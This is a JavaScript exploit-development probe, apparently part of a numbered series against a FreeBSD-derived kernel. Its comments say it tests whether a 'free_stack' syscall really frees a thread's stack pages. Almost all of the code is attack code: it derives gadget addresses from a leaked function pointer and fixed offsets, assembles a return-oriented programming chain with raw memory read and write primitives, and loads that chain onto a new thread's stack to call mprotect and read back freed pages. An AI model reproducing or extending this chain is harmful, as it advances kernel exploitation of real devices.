// probe133 — free_stack discriminator: was the anon page actually freed?
//
// probe132 showed free_stack() returns 0 and the stale BASE pages still read
// their original patterns after a fresh anon fault.  That is consistent with
// two very different states:
//   H1  the page was removed from the object and is sitting on the free list
//       (FIFO; see vm_phys_free_pages -> vm_freelist_add(..., tail=1));
//   H2  the object-type/OBJ_ONEMAPPING gate failed and nothing was freed.
//
// Discriminator: mprotect(PROT_NONE) removes the PTE (x86 cannot encode
// no-read).  A following read must then refault through vm_fault, which does
// vm_page_lookup(object, pindex):
//   H1 -> no page -> vm_page_alloc -> zero page -> read 0
//   H2 -> page still there -> remapped -> read the original pattern
//
// Layout is the probe132 one: 4 x 16 KiB at BASE, thread stack pages 0..2,
// chain in page 3, free_stack frees object pages 0 and 2.  Only page 0 is
// refaulted; page 2 is a control (no mprotect, must keep its pattern).
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;   // mov edi,[rdi]; ret
  const STORE_EDI = b + 0x2bc07;                        // mov [rsi],edi; ret
  const WRAP = t.syscall_wrapper;
  const THR = S(0x1d470);
  const THR_EXIT = S(0x1b6d0);
  const MPROT = S(0x1cb80);

  const BASE = 0x4100000000;
  const STACKSZ = 0xC000;
  const CHAIN = BASE + STACKSZ;
  const P0 = 0x1122334455667788n;
  const P2 = 0x99aabbccddeeff00n;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const fsRet = m(8), pre0 = m(8), post0 = m(8), pre2 = m(8), post2 = m(8);
  const sv = m(8);
  const tls = m(0x40), ct = m(8), pt = m(8);
  const chainArena = m(0x800);

  const w = [];
  let ci = 0;
  const e = (x) => { write64(chainArena + ci * 8, x); ci++; };
  const pr = (g, x) => { e(g); e(x); };

  // resident + TLB warm
  pr(t.pop_rdi, BASE);          pr(t.pop_rax, P0); e(t.store_rax);
  pr(t.pop_rdi, BASE + 0x8000); pr(t.pop_rax, P2); e(t.store_rax);

  // free_stack: type DEFAULT/SWAP + OBJ_ONEMAPPING -> frees pindex 0 and 2
  pr(t.pop_rax, 0x26c);
  pr(t.pop_rdi, 0); pr(t.pop_rsi, 0); pr(t.pop_rdx, 0);
  pr(t.pop_rcx, 0); pr(t.pop_r8, 0);  pr(t.pop_r9, 0);
  e(WRAP);
  pr(t.pop_rdi, fsRet); e(t.store_rax);

  // pre values (page 0 and page 2)
  pr(t.pop_rdi, BASE);          e(MOV_EDI); pr(t.pop_rsi, pre0);  e(STORE_EDI);
  pr(t.pop_rdi, BASE + 0x8000); e(MOV_EDI); pr(t.pop_rsi, pre2);  e(STORE_EDI);

  // refault page 0 only
  pr(t.pop_rdi, BASE); pr(t.pop_rsi, 0x4000); pr(t.pop_rdx, 0); e(MPROT);  // PROT_NONE
  pr(t.pop_rdi, BASE); pr(t.pop_rsi, 0x4000); pr(t.pop_rdx, 3); e(MPROT);  // PROT_READ|WRITE
  pr(t.pop_rdi, BASE); e(MOV_EDI); pr(t.pop_rsi, post0); e(STORE_EDI);

  // control: page 2 untouched, must still read P2
  pr(t.pop_rdi, BASE + 0x8000); e(MOV_EDI); pr(t.pop_rsi, post2); e(STORE_EDI);

  e(THR_EXIT);
  const chainLen = ci * 8;

  const p = m(0x68);
  write64(p + 0x00, t.pop_rax);
  write64(p + 0x08, 0);
  write64(p + 0x10, BASE);
  write64(p + 0x18, STACKSZ);
  write64(p + 0x20, tls);
  write64(p + 0x28, 0);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);

  const ts = m(16);
  write64(ts, 0);
  write64(ts + 8, 50000000n);

  const calls = [];
  calls.push({ address: S(0x1d450), args: [BASE, 0x10000, 3, 0x1012, -1, 0], tag: 'mapbase' });
  calls.push({ address: S(0x1cb00), args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ raw: [
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, chainArena,
    t.pop_rdx, chainLen,
    t.pop_rax, 4,
    t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'wchain' });
  calls.push({ raw: [
    t.pop_rdi, sv + 4, MOV_EDI,
    t.pop_rsi, CHAIN,
    t.pop_rdx, chainLen,
    t.pop_rax, 3,
    t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'rchain' });
  calls.push({ address: THR, args: [p, 0x68], tag: 'thr' });
  calls.push({ raw: [
    t.pop_rax, 240, t.pop_rdi, ts,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag: 'sleep' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'fsret', addr: fsRet, length: 8 },
    { tag: 'pre0', addr: pre0, length: 8 },
    { tag: 'post0', addr: post0, length: 8 },
    { tag: 'pre2', addr: pre2, length: 8 },
    { tag: 'post2', addr: post2, length: 8 },
  ];
  return calls;
}
